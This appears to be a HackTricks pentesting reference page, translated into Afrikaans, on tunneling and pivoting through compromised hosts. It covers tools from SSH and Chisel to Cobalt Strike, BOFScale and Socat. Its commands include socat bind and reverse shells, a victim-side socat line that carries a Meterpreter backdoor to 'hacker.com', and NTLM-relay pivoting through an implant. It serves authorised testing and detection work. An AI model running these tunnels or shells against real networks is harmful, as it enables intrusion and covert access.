# <span class="translation-source-anchor" id="tunneling-and-port-forwarding"></span>Tonnelering en poortaanstuur

{{#include ../banners/hacktricks-training.md}}

Om ’n plaaslike HTTP- of TCP-diens via ’n openbare aflosbediener beskikbaar te stel, sien [plaaslike dienste aan die internet blootstel](expose-local-to-the-internet.md). Hierdie hoofstuk dek aanstuur en pivotering tussen gashere.

## <span class="translation-source-anchor" id="nmap-tip"></span>Nmap-wenk

> [!WARNING]
> Nmap se instaanbedienerondersteuning is beperk tot TCP-verbindings en beïnvloed nie ping-, poort- of bedryfstelselbespeuringskanderings nie. Wanneer die skandeerder agter ’n SOCKS-instaanbediener is, **deaktiveer gasheerontdekking** (`-Pn`) en gebruik ’n **TCP-verbindingskandering** (`-sT`).<sup>[[5]](#references)</sup>

## **Bash**

**Gasheer -> Springgasheer -> InternA -> InternB**

Die laaste opdrag gebruik Evil-WinRM se `-u`- en `-i`-opsies om die rekening en WinRM-gasheer te identifiseer; die verstek-WinRM-poort is 5985.<sup>[[4]](#references)</sup>

```bash
# On the jump server connect the port 3333 to the 5985
mknod backpipe p;
nc -lvnp 5985 0<backpipe | nc -lvnp 3333 1>backpipe

# On InternalA accessible from Jump and can access InternalB
## Expose port 3333 and connect it to the winrm port of InternalB
exec 3<>/dev/tcp/internalB/5985
exec 4<>/dev/tcp/Jump/3333
cat <&3 >&4 &
cat <&4 >&3 &

# From the host, you can now access InternalB from the Jump server
evil-winrm -u username -i Jump
```

## **SSH**

OpenSSH kan X11-verbindings, arbitrêre TCP-poorte en Unix-domeinsokke deur sy geënkripteerde kanaal aanstuur.<sup>[[6]](#references)</sup>

Grafiese SSH-verbinding (X)

`-Y` aktiveer vertroude X11-aanstuur, en `-C` vra vir kompressie van aangestuurde data.<sup>[[6]](#references)</sup>

```bash
ssh -Y -C <user>@<ip> #-Y is less secure but faster than -X
```

### <span class="translation-source-anchor" id="remote-port2port"></span>Afgeleë Port2Port

Maak nuwe poort op SSH-bediener oop --> Ander poort

Afgeleë (`-R`)-aanstuur luister op die SSH-bediener en koppel aan die plaaslike kant; die uitdruklike bindadres bepaal watter koppelvlakke toegang tot dié luisterpoort het.<sup>[[6]](#references)</sup>

```bash
ssh -R 0.0.0.0:10521:127.0.0.1:1521 user@10.0.0.1 #Local port 1521 accessible in port 10521 from everywhere
```

```bash
ssh -R 0.0.0.0:10521:10.0.0.1:1521 user@10.0.0.1 #Remote port 1521 accessible in port 10521 from everywhere
```

### Port2Port

Plaaslike poort --> Gekompromitteerde gasheer (SSH) --> Derde_boks:Poort

Plaaslike (`-L`)-aanstuur luister op die kliënt en koppel aan die bestemming van die SSH-bedienerkant af.<sup>[[6]](#references)</sup>

```bash
ssh -i ssh_key <user>@<ip_compromised> -L <attacker_port>:<ip_victim>:<remote_port> [-p <ssh_port>] [-N -f]  #This way the terminal is still in your host
#Example
sudo ssh -L 631:<ip_victim>:631 -N -f -l <username> <ip_compromised>
```

### <span class="translation-source-anchor" id="port2hostnet-proxychains"></span>Poort-na-gasheernetwerk (proxychains)

Plaaslike poort --> Gekompromitteerde gasheer (SSH) --> Enige plek

Dinamiese (`-D`)-aanstuur skep ’n plaaslike SOCKS4/SOCKS5-luisterpoort waarvan die verbindings van die afgeleë kant af geopen word.<sup>[[6]](#references)</sup>

```bash
ssh -f -N -D <attacker_port> <username>@<ip_compromised> #All sent to local port will exit through the compromised server (use as proxy)
```

### <span class="translation-source-anchor" id="multi-hop-with-proxyjump"></span>Veelvuldige hoppe met ProxyJump

`-J`/`ProxyJump` koppel aan die teiken deur een of meer springgashere wat deur kommas geskei word. Aanstuurinstellings bly deel van die finale SSH-verbinding, dus open die SOCKS-luisterpoort hieronder bestemmings vanaf `internal-target`, nie vanaf die eerste bastion nie. Dit vermy dat jy by ’n springgasheer aanmeld en daar ’n tweede SSH-kliënt begin.<sup>[[6]](#references)</sup>

```bash
# Reach the final SSH server through two bastions
ssh -J user1@jump1:22,user2@jump2:22 user3@internal-target

# Create a local SOCKS proxy whose connections exit from internal-target
ssh -J user1@jump1,user2@jump2 -N -D 127.0.0.1:1080 user3@internal-target
```

Gasheerspesifieke opsies vir springmasjiene moet in `~/.ssh/config` geplaas word; opdragreëlkonfigurasie wat vir die bestemming bedoel is, word nie outomaties op tussengashere toegepas nie.<sup>[[6]](#references)</sup>

### <span class="translation-source-anchor" id="reverse-port-forwarding"></span>Omgekeerde poortaanstuur

Dit is nuttig om omgekeerde skulpe vanaf interne gashere deur ’n DMZ na jou gasheer te kry:

Die bediener se `GatewayPorts`-instelling bepaal of ’n afgeleë aanstuurverbinding buite die teruglus-koppelvlak mag bind; die verstekwaarde is `no`.<sup>[[7]](#references)</sup>

```bash
ssh -i dmz_key -R <dmz_internal_ip>:443:0.0.0.0:7000 root@10.129.203.111 -vN
# Now you can send a rev to dmz_internal_ip:443 and capture it in localhost:7000
# Note that port 443 must be open
# Also, remmeber to edit the /etc/ssh/sshd_config file on Ubuntu systems
# and change the line "GatewayPorts no" to "GatewayPorts yes"
# to be able to make ssh listen in non internal interfaces in the victim (443 in this case)
```

### <span class="translation-source-anchor" id="vpn-tunnel"></span>VPN-tonnel

Hierdie wortelgebaseerde voorbeeld skep tonneltoestelle op albei gashere. Die bediener moet tun-aanstuur toelaat en die gekose rekening moet toegang tot die tun-toestel hê; `PermitRootLogin yes` is een manier om die `root`-rekening hier te gebruik.<sup>[[6]](#references)[[7]](#references)</sup>\
`PermitRootLogin yes`\
`PermitTunnel yes`

```bash
ssh root@server -w any:any #This will create Tun interfaces in both devices
ip addr add 1.1.1.2/32 peer 1.1.1.1 dev tun0 #Client side VPN IP
ip link set tun0 up #Activate the client side network interface
ip addr add 1.1.1.1/32 peer 1.1.1.2 dev tun0 #Server side VPN IP
ip link set tun0 up #Activate the server side network interface
```

Aktiveer aanstuur aan die bedienerkant

```bash
echo 1 > /proc/sys/net/ipv4/ip_forward
iptables -t nat -A POSTROUTING -s 1.1.1.2 -o eth0 -j MASQUERADE
```

Stel ’n nuwe roete aan die kliëntkant in

```
route add -net 10.0.0.0/16 gw 1.1.1.1
```

> [!NOTE]
> **Sekuriteit – Terrapin-aanval (CVE-2023-48795)**  
> OpenSSH 9.6 het ’n strict-KEX-uitbreiding bygevoeg om Terrapin se aanval op die integriteit van vroeë vervoerlae teë te werk. Dateer albei eweknieë op waar moontlik en volg verskaffers se leiding vir ouer implementerings, eerder as om aan te neem dat ’n aangestuurde kanaal bloot op grond van die weergawe beskerm is.<sup>[[8]](#references)</sup>

## SSHUTTLE

Jy kan al die **verkeer** na ’n **subnetwerk** via **ssh** deur ’n gasheer **tonnel** .\
Byvoorbeeld, om al die verkeer aan te stuur wat na 10.10.10.0/24 gaan

`sshuttle` bied deursigtige instaanbediening oor SSH en ondersteun die keuse van subnette en ’n pasgemaakte SSH-opdrag, soos hieronder getoon.<sup>[[9]](#references)</sup>

```bash
pip install sshuttle
sshuttle -r user@host 10.10.10.10/24
```

Koppel met ’n private sleutel

```bash
sshuttle -D -r user@host 10.10.10.10 0/0 --ssh-cmd 'ssh -i ./id_rsa'
# -D : Daemon mode
```

## Meterpreter

Metasploit se `portfwd` ondersteun plaaslike en afgeleë aanstuur, terwyl sy SOCKS-instaanbedienermodule bedoel is om met sessieroetes of `autoroute` te werk en in hierdie voorbeelde by verstek op poort 1080 luister.<sup>[[10]](#references)[[11]](#references)[[12]](#references)</sup>

### Port2Port

Plaaslike poort --> Gekompromitteerde gasheer (aktiewe sessie) --> Third_box:Port

```bash
# Inside a meterpreter session
portfwd add -l <attacker_port> -p <Remote_port> -r <Remote_host>
```

### SOCKS

```bash
background# meterpreter session
route add <IP_victim> <Netmask> <Session> # (ex: route add 10.10.10.14 255.255.255.0 8)
use auxiliary/server/socks_proxy
run #Proxy port 1080 by default
echo "socks4 127.0.0.1 1080" > /etc/proxychains.conf #Proxychains
```

Nog ’n manier:

```bash
background #meterpreter session
use post/multi/manage/autoroute
set SESSION <session_n>
set SUBNET <New_net_ip> #Ex: set SUBNET 10.1.13.0
set NETMASK <Netmask>
run
use auxiliary/server/socks_proxy
set VERSION 4a
run #Proxy port 1080 by default
echo "socks4 127.0.0.1 1080" > /etc/proxychains.conf #Proxychains
```

## Cobalt Strike

Cobalt Strike se Beacon kan SOCKS4a/SOCKS5-verbindings deur ’n Beacon herlei; `rportfwd` bind op die gekompromitteerde gasheer, terwyl `rportfwd_local` die bestemmingsverbinding vanaf die Cobalt Strike-kliënt begin.<sup>[[13]](#references)[[14]](#references)</sup>

### <span class="translation-source-anchor" id="socks-proxy"></span>SOCKS-instaanbediener

Maak ’n poort op die Team Server oop op die koppelvlakke wat verkeer deur die Beacon moet stuur.<sup>[[13]](#references)</sup>

```bash
beacon> socks 1080
[+] started SOCKS4a server on: 1080

# Set port 1080 as proxy server in proxychains.conf
proxychains nmap -n -Pn -sT -p445,3389,5985 10.10.17.25
```

### rPort2Port

> [!WARNING]
> In hierdie geval word die **poort op die Beacon-gasheer oopgemaak**, nie op die Team Server nie, en word die verkeer na die Team Server gestuur en van daar af na die aangeduide gasheer:poort.<sup>[[14]](#references)</sup>

```bash
rportfwd [bind port] [forward host] [forward port]
rportfwd stop [bind port]
```

Die handleiding vir omgekeerde aanstuur beskryf die volgende gedrag:<sup>[[14]](#references)</sup>

- Beacon se omgekeerde poortaanstuur is ontwerp om **verkeer na die Team Server te tonnel, nie om tussen individuele masjiene aan te stuur nie**.
- Verkeer word **binne Beacon se C2-verkeer getonnel**, insluitend P2P-skakels.
- Hoë poorte vermy gewoonlik beperkings op bevoorregte poorte, maar die teikenbedryfstelsel se beleid en bestaande luisteraars geld steeds.

### <span class="translation-source-anchor" id="rport2port-local"></span>rPort2Port plaaslik

> [!WARNING]
> In hierdie geval word die **poort op die Beacon-gasheer oopgemaak**, nie op die Team Server nie, en word die **verkeer na die Cobalt Strike-kliënt gestuur** (nie na die Team Server nie) en van daar af na die aangeduide gasheer:poort.<sup>[[14]](#references)</sup>

```bash
rportfwd_local [bind port] [forward host] [forward port]
rportfwd_local stop [bind port]
```

## <span class="translation-source-anchor" id="yggdrasil-userspace-overlay-with-yggstack"></span>Yggdrasil-gebruikersruimte-oorlegnetwerk met yggstack

[Yggstack](https://github.com/yggdrasil-network/yggstack) sluit by Yggdrasil se geënkripteerde IPv6-maasnetwerk aan sonder ’n TUN-koppelvlak of administrateurregte. Dit bied ’n plaaslike SOCKS5-luisteraar vir verbindings na die oorlegnetwerk en TCP-aanstuur in enige rigting.<sup>[[64]](#references)</sup> ’n Pivot moet ’n gekonfigureerde eweknie kan bereik, en die operateur se eindpunt moet ook by die maasnetwerk aansluit om sy oorlegadres te bereik.<sup>[[65]](#references)</sup>

Genereer ’n konfigurasie en voeg ’n bereikbaar-eweknie-URI by die `Peers`-afdeling daarvan, kies dan die SOCKS-luisteraar- of afgeleë-poortblootstellingsmodus.<sup>[[64]](#references)[[65]](#references)</sup> Laasgenoemde stel ’n diens wat aan `127.0.0.1:8080` gekoppel is, beskikbaar op poort `18080` van die node se Yggdrasil-adres, nie op die gewone internet nie. Op ’n openbare maasnetwerk kan ander oorlegnodusse die blootgestelde diens bereik; ’n eweknieverbinding is dus nie ’n toegangsbeheergrens nie.<sup>[[64]](#references)[[66]](#references)</sup> Die opdragte hieronder is alternatiewe uitvoerings van dieselfde node.<sup>[[64]](#references)</sup>

```bash
./yggstack -genconf > yggdrasil.conf
# Add a peer URI to the Peers section of yggdrasil.conf first.
./yggstack -useconffile yggdrasil.conf -socks 127.0.0.1:1080
./yggstack -useconffile yggdrasil.conf -remote-tcp 18080:127.0.0.1:8080
```

’n Go-agent kan die gebruikersruimtestapel inbed in plaas daarvan om ’n afsonderlike `yggstack`-proses te begin. ESET het ’n implementering beskryf wat by elke aanvang ’n nuwe Ed25519-identiteit gegenereer het, wat sy oorleg-IPv6-adres verander het, en leë `NodeInfo` plus `NodeInfoPrivacy` gestel het om die hoeveelheid bekendgemaakte nodusmetadata te beperk. Dit het met ’n HTTPS-eindpunt binne die maasnetwerk gekommunikeer en kon ’n plaaslike TCP-luisteraar via sy oorlegadres beskikbaar stel.<sup>[[64]](#references)[[67]](#references)</sup>

Die oorlegnetwerk kan die eindbestemming vir ’n gewone uitgaande-verkeer-aansig verberg, maar nie die eweknieverbindings of die bron-IP wat vir direkte eweknieë sigbaar is nie. Yggdrasil bied nie anonimiteit nie.<sup>[[66]](#references)[[67]](#references)</sup> Sien [netwerkprivaatheid en anonieme konnektiwiteit](../privacy/network-privacy-and-anonymous-connectivity.md) vir die onderskeid tussen geënkripteerde vervoer en anonimiteit.

## <span class="translation-source-anchor" id="tailcat-accountless-userspace-tcp-forwarding"></span>Tailcat: rekeninglose TCP-aanstuur in gebruikersruimte

Tailcat gebruik Tailscale se WireGuard/NAT-deurkruising/DERP-datavlak sonder die Tailscale-beheervlak. Dit vereis nóg ’n Tailscale-rekening nóg administrateurregte, en dit installeer nie gasheerroetes of verander DNS nie. Anders as [Tailscale Serve/Funnel](expose-local-to-the-internet.md#tailscale-funnel--serve) of die in-proses [BOFScale-tailnet](#bofscale---cdn-fronted-in-process-tailnet), deel die bediener ’n *tailcat-adres* buite die band uit. Die kliënt gebruik daardie adres om ’n poort te bereik waarop die afgeleë nodus luister.<sup>[[62]](#references)</sup>

Vir ’n TCP-diens wat reeds op poort `4444` op die afgeleë nodus luister, begin `serve` daar en gee die adres wat dit vertoon aan `forward` op die kliënt. Die tweede opdrag bind by verstek aan `127.0.0.1:18080`, sodat ’n plaaslike proses wat slegs gewone TCP-sokke ondersteun, aan daardie loopback-poort kan koppel terwyl Tailcat sy verkeer na afgeleë poort `4444` stuur.<sup>[[62]](#references)</sup> Die poortnommers is nie spesiaal vir Tailcat nie.<sup>[[62]](#references)</sup>

```bash
# Remote node with a service on localhost:4444
tailcat serve 4444
# Client node; replace the placeholder with the address printed above
tailcat forward <tc-address> 18080:4444
```

Die adres bevat die bediener se WireGuard-openbare sleutel en, by verstek in huidige vrystellings, ’n vooraf gedeelde sleutel. Beskou dit as ’n aanmeldbewys: ’n onbeperkte bediener aanvaar ’n eweknie wat die adres ken. ’n Tydelike adres hou op werk wanneer die bediener afsluit. ’n Gestoorde `default`-sleutel laat gewone `serve` ’n stabiele adres by latere lopies hergebruik, daarom moet jy die opstartboodskap nagaan en kliënte met `serve --allow` beperk as die adres moontlik blootgestel word.<sup>[[62]](#references)</sup>

Verbindings kan ’n direkte UDP-pad of ’n DERP-aflos gebruik. Dit vermy die vereiste van ’n toegewyde C2-domein, maar laat nie die netwerkaktiwiteit verdwyn nie.<sup>[[62]](#references)[[63]](#references)</sup>

## <span class="translation-source-anchor" id="bofscale---cdn-fronted-in-process-tailnet"></span>BOFScale – tailnet binne die proses, met CDN-voorkant

[BOFScale](https://github.com/NetSPI/BOFscale) laat ’n aangepaste Tailscale-oorleg binne ’n Windows C2-inplanting loop sonder om ’n TUN-drywer of -diens te installeer. Die drie komponente daarvan is ’n asinkrone CGo `c-shared` `tailscaled` BOF-PE, ’n klein C++ BOF-PE wat met die plaaslike API kommunikeer, en ’n asinkrone `socksportfwd` TCP-na-SOCKS5-brug.<sup>[[53]](#references)[[54]](#references)</sup>

### <span class="translation-source-anchor" id="cdn-compatible-ts2021-and-derp"></span>CDN-versoenbare TS2021 en DERP

Tailscale gebruik gewoonlik eie HTTP-opgraderings vir die Noise-gebaseerde TS2021-beheerkanaal en DERP-aflos. BOFScale behou daardie greepstrome, maar dra hulle in RFC 6455-WebSockets oor, met `Sec-WebSocket-Protocol: ts2021` of `derp`, sodat ’n operateurbeheerde Headscale/DERP-oorsprong agter ’n CDN kan sit wat slegs standaard WebSocket-opgraderings aanvaar. Die aangepaste kliënt probeer TS2021 weer oor WebSockets ná HTTP `500`, probeer DERP weer ná HTTP `426`, en laat die DERP-WebSocket-skakelaar die gasheer se instaanbedienerkonfigurasie eerbiedig; die BOF stel `TS_DEBUG_DERP_WS_CLIENT=1` in om die eerste poging, wat bekend is dat dit misluk, oor te slaan.<sup>[[53]](#references)[[54]](#references)</sup>

Die CDN en oorspronginstaanbediener moet WebSocket-opgraderings vir `/ts2021` en `/derp` behou, `/key` as gewone HTTP aanstuur, en interne lees-/skryftydlimiete deaktiveer omdat aflossessies onbepaald lank oop kan bly. Die verskafte Headscale-konfigurasie aktiveer `verify_clients`, publiseer slegs die operateur se ingebedde DERP-kaart, en laat `derp.urls` leeg om te keer dat daar na Tailscale-beheerde aflosse teruggeval word.<sup>[[53]](#references)[[54]](#references)</sup>

### <span class="translation-source-anchor" id="in-process-daemon-and-named-pipe-control"></span>In-proses-daemon en beheer via benoemde pyp

Tensy dit oorskryf word, begin die BOF-ingangspunt `tailscaled` met `-tun=userspace-networking`, `-state mem:` en `-no-logs-no-support`, en skep dan ’n pyp met ’n UUID as naam. Dit herlei Go se stdout/stderr deur ’n OS-pyp na die Beacon-uitvoer-API, sodat die volledige daemon en Go-looptyd inwonend bly, maar toestand en logboeke nie na ’n Tailscale-gids geskryf word nie.<sup>[[53]](#references)[[54]](#references)</sup>

Die liggewigkliënt boots Tailscale se plaaslike HTTP/1.0-API oor daardie pyp na. Dit maak die pyp oop met `SECURITY_SQOS_PRESENT | SECURITY_IMPERSONATION` omdat die daemon se `safesocket`-laag die pypkliënt naboots, `Tailscale-Cap: 125` stuur en die plaaslike API na `up`, `down`, `status`, roete-advertering en afskakelbewerkings karteer.<sup>[[53]](#references)[[54]](#references)</sup>

> [!WARNING]
> Moenie ’n handmatig gekarteerde Go BOF-PE ontlaai nadat jy die daemon gevra het om af te sluit nie: runtime- en vullisversamelaar-goroutines kan aanhou uitvoer uit geheue wat die laaier ontkarteer. Laat `tailscaled` in ’n opofferingsproses loop en beëindig daardie proses vir finale opruiming.<sup>[[54]](#references)</sup>

### <span class="translation-source-anchor" id="bridge-host-originated-traffic-through-userspace-socks5"></span>Brug gasheergeïnisieerde verkeer deur gebruikersruimte-SOCKS5

Inkomende tailnet-verbindings en geadverteerde subnetroetes werk binne die gebruikersruimtenetwerkstapel, maar gewone prosesse op die gekompromitteerde gasheer het geen OS-roete na die oorlegnetwerk nie. `socksportfwd` luister daarom op ’n TCP-poort wat vanaf die slagoffer bereikbaar is, onderhandel SOCKS5 `NO AUTH` met die daemon se `0.0.0.0:1080`-luisteraar, stuur `CONNECT` vir ’n tailnet-bestemming en herlei albei rigtings asínkroon. Wanneer die teiken ’n MagicDNS-naam is, gebruik dit `ATYP_DOMAIN`, sodat `tailscaled` die naam kan oplos sonder om dit aan die Windows-oplosser bloot te stel.<sup>[[53]](#references)[[54]](#references)</sup>

’n Minimale operateurwerkvloei word hieronder getoon; sowel die operateurnodus as die implantaat moet die aangepaste binêre lêers gebruik, want die standaardweergawe van Tailscale kan nie deur hierdie CDN-ontwerp beweeg nie.<sup>[[53]](#references)[[54]](#references)</sup>

```bash
HEADSCALE_HOSTNAME=<cdn-hostname> docker compose up
# Start tailscaled as an asynchronous BOF and copy its printed pipe name
tailscaled
tailscale --socket '\\.\pipe\<uuid>' up --auth-key <key> --login-server https://<cdn-hostname>
tailscale --socket '\\.\pipe\<uuid>' set --advertise-routes <victim-cidr>
socksportfwd --t <operator-magicdns-name> --tp 8888 --p 8888
```

Die plaaslike aanstuur kan die oënskynlike verifikasieluisteraar van die herleidingsnutsding skei: dwing ’n masjien om te verifieer by die gekompromitteerde gasheer se gebonde poort, stuur dit deur die tailnet aan na `ntlmrelayx`, en herlei dit verder na AD CS, LDAP, HTTP, SMB of ’n ander versoenbare teiken. Sien [WebDAV NTLM-dwang](../windows-hardening/ntlm/places-to-steal-ntlm-creds.md#webdav-auth-coercion--credential-validation-via-davclntdlldavsetcookie) en [ESC8-herleiding na AD CS](../windows-hardening/active-directory-methodology/ad-certificates/domain-escalation.md#ntlm-relay-to-ad-cs-http-endpoints--esc8) vir die kwesbaarheidspesifieke stadiums; BOFScale is slegs die vervoermiddel.<sup>[[54]](#references)</sup>

### <span class="translation-source-anchor" id="detection"></span>Opsporing

Soek na die kombinasie eerder as na ’n enkele swak aanduiding: ’n Go-runtime in ’n proses wat gewoonlik nie op Go gebaseer is nie, ’n UUID-pyp met permissiewe SDDL `D:(A;;GA;;;WD)`, ’n onverwagte SOCKS-luisteraar by `0.0.0.0:1080` en langdurige TLS-WebSockets na CDN-adresse. Met TLS-inspeksie, merk `Sec-WebSocket-Protocol: derp` of `ts2021` aan wanneer die eienaarproses nie ’n gemagtigde `tailscaled`-diens is nie. Die bewaarplek se `bofscale.yar`-reëls bied geheuehandtekeninge vir al drie BOF-PE-komponente.<sup>[[53]](#references)[[54]](#references)</sup>

## reGeorg

[https://github.com/sensepost/reGeorg](https://github.com/sensepost/reGeorg)

Die projek verskaf webtonnel-eindpunte soos `tunnel.aspx`, `tunnel.ashx`, `tunnel.jsp` en `tunnel.php`; laai een ondersteunde eindpunt op voordat jy die plaaslike instaanbediener begin.<sup>[[15]](#references)</sup>

```bash
python reGeorgSocksProxy.py -p 8080 -u http://upload.sensepost.net:8080/tunnel/tunnel.jsp
```

## Chisel

Jy kan dit aflaai vanaf die vrystellingsblad van [https://github.com/jpillora/chisel](https://github.com/jpillora/chisel)\
Chisel vervoer TCP/UDP-verkeer oor HTTP met ’n SSH-beskermde verbinding; gebruik versoenbare kliënt-/bediener-bouweergawes en kontroleer die opdragsintaksis van die gekose vrystelling.<sup>[[16]](#references)</sup>

### <span class="translation-source-anchor" id="socks-1"></span>sokkies

```bash
./chisel server -p 8080 --reverse #Server -- Attacker
./chisel-x64.exe client 10.10.14.3:8080 R:socks #Client -- Victim
#And now you can use proxychains with port 1080 (default)

./chisel server -v -p 8080 --socks5 #Server -- Victim (needs to have port 8080 exposed)
./chisel client -v 10.10.10.10:8080 socks #Attacker
```

### <span class="translation-source-anchor" id="port-forwarding"></span>Poortaanstuur

```bash
./chisel_1.7.6_linux_amd64 server -p 12312 --reverse #Server -- Attacker
./chisel_1.7.6_linux_amd64 client 10.10.14.20:12312 R:4505:127.0.0.1:4505 #Client -- Victim
```

## wstunnel

[`wstunnel`](https://github.com/erebe/wstunnel) vervoer statiese of dinamiese aanstuurverbindings oor WebSocket, HTTP/2 of WebTransport (HTTP/3 oor QUIC). Huidige bouwe ondersteun TCP, UDP, Unix-sokke, stdio, SOCKS5, HTTP-instaanbediening en Linux-deursigtige-instaanbediener-luisteraars in beide voorwaartse en omgekeerde modusse.<sup>[[52]](#references)</sup>

### <span class="translation-source-anchor" id="reverse-socks5-pivot"></span>Omgekeerde SOCKS5-pivot

Laat die bediener op die aanvaller loop en laat die pivot uitwaarts koppel met `-R`. In hierdie rigting word die SOCKS5-luisteraar op die **bediener** geskep, terwyl die aangevraagde verbindings vanaf die **kliënt/pivot** -netwerk ontstaan.<sup>[[52]](#references)</sup>

```bash
# Attacker: use a certificate valid for pivot.example
wstunnel server --tls-certificate cert.pem --tls-private-key key.pem wss://0.0.0.0:443

# Pivot: expose an attacker-side, loopback-only SOCKS5 listener
wstunnel client --tls-verify-certificate \
  -R 'socks5://127.0.0.1:1080' wss://pivot.example:443

# Attacker
proxychains nmap -n -Pn -sT -p 445,3389 10.10.10.0/24
```

’n Omgekeerde statiese aanstuur gebruik dieselfde rigting. Die volgende voorbeeld stel `10.10.10.20:445`, soos dit deur die pivot bereik word, op aanvaller se loopback-poort `8445` beskikbaar:<sup>[[52]](#references)</sup>

```bash
wstunnel client --tls-verify-certificate \
  -R 'tcp://127.0.0.1:8445:10.10.10.20:445' wss://pivot.example:443
```

### <span class="translation-source-anchor" id="egress-and-transport-details"></span>Uitgaande verbindings en vervoerinligting

- Voeg `-p http://user:pass@proxy:8080` by die kliënt om deur ’n eksplisiete HTTP-instaanbediener te koppel. Gebruik `socks5h://127.0.0.1:1080` in kliënte soos `curl` (of aktiveer instaanbediende DNS in die toepassing) sodat interne name aan die ander kant van die tonnel opgelos word, eerder as om dit na die plaaslike resolver te laat uitlek.<sup>[[52]](#references)</sup>
- `wss://` kies TLS-beskermde WebSocket. ’n `https://`-kliënt kies HTTP/2, maar buffering of omskakeling na HTTP/1 deur omgekeerde instaanbedieners/CDN’s breek dikwels die tweerigtingstroom; stel die wstunnel-bediener direk bloot wanneer jy hierdie modus toets.<sup>[[52]](#references)</sup>
- `wts://` kies WebTransport oor QUIC. Begin die bediener met `--enable-webtransport` (of ’n `wts://`-luister-URL) en laat UDP op die luisterpoort toe. Hierdie modus kan nie deur ’n konvensionele HTTP-`CONNECT`-instaanbediener werk nie, omdat daardie instaanbediener TCP vervoer.<sup>[[52]](#references)</sup>

> [!WARNING]
> Die stroomopprojek waarsku dat sy ingebedde selfondertekende sertifikaat nie as privaatheidsbeskerming beskou moet word nie. Verkies ’n geldige pasgemaakte sertifikaat saam met `--tls-verify-certificate` (of mTLS), hou instaanbedienerluisteraars op loopback tensy afstandtoegang doelbewus is, en tonnel reeds-veilige protokolle wanneer vertroulikheid belangrik is.<sup>[[52]](#references)</sup>

## Ligolo-ng

[https://github.com/nicocha30/ligolo-ng](https://github.com/nicocha30/ligolo-ng)

Die Ligolo-ng-kitsbegin beskryf ’n TUN-koppelvlak op die instaanbediener, sertifikaatvingerafdrukvalidering vir die agent, en roete-opstelling vir die getonnelde netwerk.<sup>[[17]](#references)</sup>

### <span class="translation-source-anchor" id="tunneling"></span>Tonnelering

```bash
# Start proxy server and automatically generate self-signed TLS certificates -- Attacker
sudo ./proxy -selfcert
# Create an interface named "ligolo" -- Attacker
interface_create --name "ligolo"
# Print the currently used certificate fingerprint -- Attacker
certificate_fingerprint
# Start the agent with certification validation -- Victim
./agent -connect <ip_proxy>:11601 -v -accept-fingerprint <fingerprint>
# Select the agent -- Attacker
session
1
# Start the tunnel on the proxy server -- Attacker
tunnel_start --tun "ligolo"
# Display the agent's network configuration -- Attacker
ifconfig
# Create a route to the agent's specified network -- Attacker
interface_add_route --name "ligolo" --route <network_address_agent>/<netmask_agent>
# Display the tun interfaces -- Attacker
interface_list
```

### <span class="translation-source-anchor" id="agent-binding-and-listening"></span>Binding en luister op die agent

Ligolo-ng kan luisteraars op die agent byvoeg wat na ’n adres aan die instaanbedienerkant aanstuur, en sy gereserveerde `240.0.0.0/4`-reeks kan herlei word om agent-plaaslike dienste te bereik.<sup>[[18]](#references)[[19]](#references)</sup>

```bash
# Establish a tunnel from the proxy server to the agent
# Create a TCP listening socket on the agent (0.0.0.0) on port 30000 and forward incoming TCP connections to the proxy (127.0.0.1) on port 10000 -- Attacker
listener_add --addr 0.0.0.0:30000 --to 127.0.0.1:10000 --tcp
# Display the currently running listeners on the agent -- Attacker
listener_list
```

### <span class="translation-source-anchor" id="access-agents-local-ports"></span>Toegang tot die agent se plaaslike poorte

```bash
# Establish a tunnel from the proxy server to the agent
# Create a route to redirect traffic for 240.0.0.1 to the Ligolo-ng interface to access the agent's local services -- Attacker
interface_add_route --name "ligolo" --route 240.0.0.1/32
```

## Rpivot

[https://github.com/klsecservices/rpivot](https://github.com/klsecservices/rpivot)

Rpivot begin die omgekeerde tonnel vanaf die slagoffer en stel ’n SOCKS4-instaanbediener op die aanvaller se loopback-adres beskikbaar; die README beskryf ook NTLM-instaanbedieneraanmeldbesonderhede en hash-opsies.<sup>[[20]](#references)</sup>

```bash
attacker> python server.py --server-port 9999 --server-ip 0.0.0.0 --proxy-ip 127.0.0.1 --proxy-port 1080
```

```bash
victim> python client.py --server-ip <rpivot_server_ip> --server-port 9999
```

Pivot deur **NTLM-instaanbediener**

```bash
victim> python client.py --server-ip <rpivot_server_ip> --server-port 9999 --ntlm-proxy-ip <proxy_ip> --ntlm-proxy-port 8080 --domain CONTOSO.COM --username Alice --password P@ssw0rd
```

```bash
victim> python client.py --server-ip <rpivot_server_ip> --server-port 9999 --ntlm-proxy-ip <proxy_ip> --ntlm-proxy-port 8080 --domain CONTOSO.COM --username Alice --hashes 9b9850751be2515c8231e5189015bbe6:49ef7638d69a01f26d96ed673bf50c45
```

## **Socat**

[https://github.com/andrew-d/static-binaries](https://github.com/andrew-d/static-binaries)

Socat kombineer adressoorte soos `TCP-LISTEN`, `EXEC`, `SOCKS4A`, `OPENSSL` en `PROXY`; die voorbeelde hieronder kombineer hierdie gedokumenteerde eindpunte.<sup>[[21]](#references)</sup>

### <span class="translation-source-anchor" id="bind-shell"></span>Bind-dop

```bash
victim> socat TCP-LISTEN:1337,reuseaddr,fork EXEC:bash,pty,stderr,setsid,sigint,sane
attacker> socat FILE:`tty`,raw,echo=0 TCP4:<victim_ip>:1337
```

### <span class="translation-source-anchor" id="reverse-shell"></span>Omgekeerde dop

```bash
attacker> socat TCP-LISTEN:1337,reuseaddr FILE:`tty`,raw,echo=0
victim> socat TCP4:<attackers_ip>:1337 EXEC:bash,pty,stderr,setsid,sigint,sane
```

### Port2Port

```bash
socat TCP4-LISTEN:<lport>,fork TCP4:<redirect_ip>:<rport> &
```

### <span class="translation-source-anchor" id="port2port-through-socks"></span>Port2Port deur socks

```bash
socat TCP4-LISTEN:1234,fork SOCKS4A:127.0.0.1:google.com:80,socksport=5678
```

### <span class="translation-source-anchor" id="meterpreter-through-ssl-socat"></span>Meterpreter deur SSL Socat

```bash
#Create meterpreter backdoor to port 3333 and start msfconsole listener in that port
attacker> socat OPENSSL-LISTEN:443,cert=server.pem,cafile=client.crt,reuseaddr,fork,verify=1 TCP:127.0.0.1:3333
```

```bash
victim> socat.exe TCP-LISTEN:2222 OPENSSL,verify=1,cert=client.pem,cafile=server.crt,connect-timeout=5|TCP:hacker.com:443,connect-timeout=5
#Execute the meterpreter
```

Jy kan met socat se gedokumenteerde `PROXY`-adressoort deur ’n **proxy sonder verifikasie** gaan deur hierdie reël in die slagoffer se konsole uit te voer in plaas van die vorige een.<sup>[[21]](#references)</sup>

```bash
